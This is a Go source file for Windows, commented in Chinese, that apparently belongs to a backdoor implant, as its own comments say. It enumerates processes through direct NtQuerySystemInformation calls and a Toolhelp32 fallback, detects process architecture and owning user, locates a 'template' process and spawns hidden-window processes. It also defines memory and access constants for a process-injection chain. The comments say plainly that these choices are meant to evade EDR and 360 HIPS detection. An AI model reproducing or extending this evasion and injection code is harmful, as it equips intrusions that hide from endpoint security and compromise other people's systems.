//go:build windows

package main

// Windows 进程快照的公共部分：进程信息读取、Toolhelp32 枚举、模板进程定位。
//
// 采集顺序（collectProcessesNative）：
//  1. NtQuerySystemInformation(SystemProcessInformation) —— 直接系统调用，不创建
//     快照句柄、不拉子进程，EDR 看不到 CreateToolhelp32Snapshot 类调用；
//  2. Toolhelp32 快照 —— Nt 层不可用时的兜底；
//  3. 不再使用 wmic / tasklist 子进程：在 360 等 HIPS 上，“后门拉 tasklist”
//     本身就是强拦截特征（旧实现实测会被连带终止宿主进程）。

import (
	"fmt"
	"runtime"
	"strings"
	"syscall"
	"unsafe"
)

// Win32 常量（syscall 未导出的按 Platform SDK 取值）。
const (
	th32csSnapProcess = 0x00000002
	// processQueryLimitedInfo / processQueryInformation 用于路径与令牌查询。
	processQueryLimitedInfo = 0x1000
	processQueryInformation = 0x0400
	tokenQuery              = 0x0008
	tokenUserInfo           = 1
	// winMaxImagePath 是进程映像路径缓冲上限（含 NUL；Win32 长路径上限）。
	winMaxImagePath = 32768

	// 进程/线程访问权限（ntdll 层与 kernel32 层共用同一套取值）。
	ntAccessProcessTerminate        = 0x0001
	ntAccessProcessCreateThread     = 0x0002
	ntAccessProcessVMOperation      = 0x0008
	ntAccessProcessVMRead           = 0x0010
	ntAccessProcessVMWrite          = 0x0020
	ntAccessProcessQueryInformation = 0x0400
	ntAccessProcessSuspendResume    = 0x0800
	ntAccessProcessQueryLimited     = 0x1000
	ntAccessProcessSynchronize      = 0x00100000
	ntAccessThreadTerminate         = 0x0001
	ntAccessThreadSuspendResume     = 0x0002
	ntAccessThreadGetContext        = 0x0008
	ntAccessThreadSetContext        = 0x0010
	ntAccessThreadSetInformation    = 0x0020
	ntAccessThreadQueryInformation  = 0x0040
	ntAccessThreadSynchronize       = 0x00100000

	// 远程内存分配/保护常量（注入链路共用）。
	injMemCommit            = 0x00001000
	injMemReserve           = 0x00002000
	injMemRelease           = 0x00008000
	injPageReadOnly         = 0x02
	injPageReadWrite        = 0x04
	injPageExecuteRead      = 0x20
	injPageExecuteReadWrite = 0x40
)

// 公共 kernel32 / advapi32 原生入口。
var (
	procWinKernel32 = syscall.NewLazyDLL("kernel32.dll")
	procWinAdvapi32 = syscall.NewLazyDLL("advapi32.dll")

	spCreateSnapshot   = procWinKernel32.NewProc("CreateToolhelp32Snapshot")
	spProcess32First   = procWinKernel32.NewProc("Process32FirstW")
	spProcess32Next    = procWinKernel32.NewProc("Process32NextW")
	spQueryFullPath    = procWinKernel32.NewProc("QueryFullProcessImageNameW")
	spSessionID        = procWinKernel32.NewProc("ProcessIdToSessionId")
	spOpenProcessTok   = procWinAdvapi32.NewProc("OpenProcessToken")
	spGetTokenInfo     = procWinAdvapi32.NewProc("GetTokenInformation")
	spLookupAccountSid = procWinAdvapi32.NewProc("LookupAccountSidW")
	spIsWow64Process2  = procWinKernel32.NewProc("IsWow64Process2")
	spIsWow64Process   = procWinKernel32.NewProc("IsWow64Process")
	spGetCurrentProc   = procWinKernel32.NewProc("GetCurrentProcess")
)

// Windows PE machine 常量（IsWow64Process2 的 ProcessMachine/NativeMachine）。
const (
	imageFileMachineAMD64 = 0x8664
	imageFileMachineI386  = 0x014c
	imageFileMachineARM64 = 0xaa64
)

// winArch 返回目标进程的实际架构：x86 / x64 / arm64；取不到时返回空串。
//
// 优先 IsWow64Process2（Win10 1709+，可区分 32 位/64 位与原生机器）；Win7 等
// 没有该导出时回退 IsWow64Process，并用当前进程是否 WOW64 判断宿主机是否为
// 64 位系统（32 位后门跑在 64 位系统上时，目标“非 WOW64”即原生 64 位）。
func winArch(pid uint32) string {
	h, err := winOpenProcess(pid, processQueryLimitedInfo)
	if err != nil {
		h, err = winOpenProcess(pid, processQueryInformation)
	}
	if err != nil || h == 0 {
		return ""
	}
	defer syscall.CloseHandle(h)
	return winArchHandle(h)
}

// winArchHandle 用已打开的进程句柄判定目标架构。
func winArchHandle(h syscall.Handle) string {
	if h == 0 {
		return ""
	}
	if err := spIsWow64Process2.Find(); err == nil {
		var procMachine, nativeMachine uint16
		r, _, _ := spIsWow64Process2.Call(uintptr(h),
			uintptr(unsafe.Pointer(&procMachine)), uintptr(unsafe.Pointer(&nativeMachine)))
		if r != 0 {
			machine := procMachine
			if machine == 0 {
				machine = nativeMachine
			}
			switch machine {
			case imageFileMachineAMD64:
				return "x64"
			case imageFileMachineI386:
				return "x86"
			case imageFileMachineARM64:
				return "arm64"
			}
			return ""
		}
	}
	var wow int32
	r, _, _ := spIsWow64Process.Call(uintptr(h), uintptr(unsafe.Pointer(&wow)))
	if r == 0 {
		return ""
	}
	if wow != 0 {
		return "x86"
	}
	switch runtime.GOARCH {
	case "amd64":
		return "x64"
	case "386":
		// 32 位后门跑在 64 位系统上：当前进程本身是 WOW64；目标不是 WOW64
		// 说明它是原生 64 位进程。跑在 32 位系统上时所有进程都是 x86。
		cur, _, _ := spGetCurrentProc.Call()
		var curWow int32
		r2, _, _ := spIsWow64Process.Call(cur, uintptr(unsafe.Pointer(&curWow)))
		if r2 != 0 && curWow != 0 {
			return "x64"
		}
		return "x86"
	}
	return ""
}

// processEntry32 是 PROCESSENTRY32W。
type processEntry32 struct {
	Size            uint32
	Usage           uint32
	ProcessID       uint32
	DefaultHeapID   uintptr
	ModuleID        uint32
	Threads         uint32
	ParentProcessID uint32
	PriClassBase    int32
	Flags           uint32
	ExeFile         [260]uint16
}

// collectProcessesNative 用 Nt 直接调用优先、Toolhelp32 兜底采集进程列表，
// 全程不创建子进程。
func collectProcessesNative() ([]procEntry, error) {
	if entries, err := collectProcessesNt(); err == nil && len(entries) > 0 {
		return entries, nil
	}
	return collectProcessesToolhelp()
}

// collectProcessesToolhelp 用 Toolhelp32 快照采集进程列表（兜底路径）。
func collectProcessesToolhelp() ([]procEntry, error) {
	snap, _, _ := spCreateSnapshot.Call(th32csSnapProcess, 0)
	if snap == ^uintptr(0) || snap == 0 {
		return nil, fmt.Errorf("CreateToolhelp32Snapshot 失败")
	}
	defer syscall.CloseHandle(syscall.Handle(snap))

	var pe processEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	ok, _, _ := spProcess32First.Call(snap, uintptr(unsafe.Pointer(&pe)))
	entries := make([]procEntry, 0, 256)
	for ok != 0 {
		e := procEntry{
			PID:  int32(pe.ProcessID),
			PPID: int32(pe.ParentProcessID),
			Name: syscall.UTF16ToString(pe.ExeFile[:]),
		}
		if h, err := winOpenProcess(pe.ProcessID, processQueryLimitedInfo); err == nil {
			e.Arch = winArchHandle(h)
			e.Path = processImagePath(pe.ProcessID, h)
			e.User = processUser(h)
			var sid uint32
			if r, _, _ := spSessionID.Call(uintptr(pe.ProcessID), uintptr(unsafe.Pointer(&sid))); r != 0 {
				e.Session = int32(sid)
			}
			syscall.CloseHandle(h)
		}
		entries = append(entries, e)
		pe.Size = uint32(unsafe.Sizeof(pe))
		ok, _, _ = spProcess32Next.Call(snap, uintptr(unsafe.Pointer(&pe)))
	}
	if len(entries) == 0 {
		return nil, fmt.Errorf("进程快照为空")
	}
	return entries, nil
}

// processImagePath 取进程映像完整路径（QueryFullProcessImageNameW）。
func processImagePath(pid uint32, h syscall.Handle) string {
	if h == 0 {
		var err error
		h, err = winOpenProcess(pid, processQueryLimitedInfo)
		if err != nil {
			return ""
		}
		defer syscall.CloseHandle(h)
	}
	buf := make([]uint16, 520)
	size := uint32(len(buf))
	r, _, _ := spQueryFullPath.Call(uintptr(h), 0, uintptr(unsafe.Pointer(&buf[0])), uintptr(unsafe.Pointer(&size)))
	if r == 0 {
		return ""
	}
	return syscall.UTF16ToString(buf[:size])
}

// processUser 尽量取 域\用户名；失败返回空串（不影响列表主体）。
func processUser(h syscall.Handle) string {
	if h == 0 {
		return ""
	}
	var tok syscall.Handle
	if r, _, _ := spOpenProcessTok.Call(uintptr(h), tokenQuery, uintptr(unsafe.Pointer(&tok))); r == 0 {
		return ""
	}
	defer syscall.CloseHandle(tok)
	var size uint32
	spGetTokenInfo.Call(uintptr(tok), tokenUserInfo, 0, 0, uintptr(unsafe.Pointer(&size)))
	if size == 0 || size > 4096 {
		return ""
	}
	buf := make([]byte, size)
	if r, _, _ := spGetTokenInfo.Call(uintptr(tok), tokenUserInfo, uintptr(unsafe.Pointer(&buf[0])), uintptr(size), uintptr(unsafe.Pointer(&size))); r == 0 {
		return ""
	}
	sid := *(*uintptr)(unsafe.Pointer(&buf[0]))
	name := make([]uint16, 256)
	domain := make([]uint16, 256)
	nlen := uint32(len(name))
	dlen := uint32(len(domain))
	var use uint32
	if r, _, _ := spLookupAccountSid.Call(0, sid,
		uintptr(unsafe.Pointer(&name[0])), uintptr(unsafe.Pointer(&nlen)),
		uintptr(unsafe.Pointer(&domain[0])), uintptr(unsafe.Pointer(&dlen)),
		uintptr(unsafe.Pointer(&use))); r == 0 {
		return ""
	}
	u := syscall.UTF16ToString(name[:nlen])
	d := syscall.UTF16ToString(domain[:dlen])
	if d != "" {
		return d + `\` + u
	}
	return u
}

// templateImagePath 用 QueryFullProcessImageNameW 取模板进程的完整映像路径。
func templateImagePath(pid int) (string, error) {
	h, err := winOpenProcess(uint32(pid), processQueryLimitedInfo)
	if err != nil {
		return "", fmt.Errorf("打开模板进程 %d 失败：%v", pid, err)
	}
	defer syscall.CloseHandle(h)

	buf := make([]uint16, 1024)
	for {
		size := uint32(len(buf))
		ret, _, lastErr := spQueryFullPath.Call(
			uintptr(h), 0,
			uintptr(unsafe.Pointer(&buf[0])), uintptr(unsafe.Pointer(&size)))
		if ret != 0 {
			if size == 0 || int(size) > len(buf) {
				return "", fmt.Errorf("获取模板进程映像路径失败：返回长度非法")
			}
			return syscall.UTF16ToString(buf[:size]), nil
		}
		// ERROR_INSUFFICIENT_BUFFER 时 size 回带所需长度（含结尾 NUL）：按需重试一次。
		if int(size) > len(buf) && int(size) <= winMaxImagePath {
			buf = make([]uint16, size)
			continue
		}
		return "", fmt.Errorf("获取模板进程映像路径失败：%v", lastErr)
	}
}

// templateImageName 回落到 Toolhelp32 快照取模板进程的映像基名。
func templateImageName(pid uint32) (string, error) {
	snapshot, err := syscall.CreateToolhelp32Snapshot(th32csSnapProcess, 0)
	if err != nil {
		return "", fmt.Errorf("创建进程快照失败：%v", err)
	}
	defer syscall.CloseHandle(snapshot)

	var entry syscall.ProcessEntry32
	entry.Size = uint32(unsafe.Sizeof(entry))
	if err := syscall.Process32First(snapshot, &entry); err != nil {
		return "", fmt.Errorf("枚举进程快照失败：%v", err)
	}
	for {
		if entry.ProcessID == pid {
			name := syscall.UTF16ToString(entry.ExeFile[:])
			if name == "" {
				return "", fmt.Errorf("进程 %d 的映像名为空", pid)
			}
			return name, nil
		}
		if err := syscall.Process32Next(snapshot, &entry); err != nil {
			break
		}
	}
	return "", fmt.Errorf("进程快照里找不到 PID %d", pid)
}

// spawnHiddenProcess 以指定映像路径创建一个隐藏窗口的新进程，返回进程句柄。
func spawnHiddenProcess(imagePath string) (syscall.Handle, error) {
	cmdline, err := syscall.UTF16PtrFromString(imagePath)
	if err != nil {
		return 0, fmt.Errorf("映像路径非法：%v", err)
	}
	var si syscall.StartupInfo
	var pi syscall.ProcessInformation
	si.Cb = uint32(unsafe.Sizeof(si))
	si.Flags = syscall.STARTF_USESHOWWINDOW
	si.ShowWindow = syscall.SW_HIDE
	const createNewConsole = 0x00000010
	if err := syscall.CreateProcess(nil, cmdline, nil, nil, false,
		createNewConsole, nil, nil, &si, &pi); err != nil {
		return 0, err
	}
	// 主线程句柄本进程不用，立即关闭；进程句柄交给调用方。
	_ = syscall.CloseHandle(pi.Thread)
	return pi.Process, nil
}

// trimTrailingNUL 去掉 UTF-16 转换后可能残留的 NUL（用于日志/结果展示）。
func trimTrailingNUL(s string) string {
	return strings.TrimRight(s, "\x00")
}
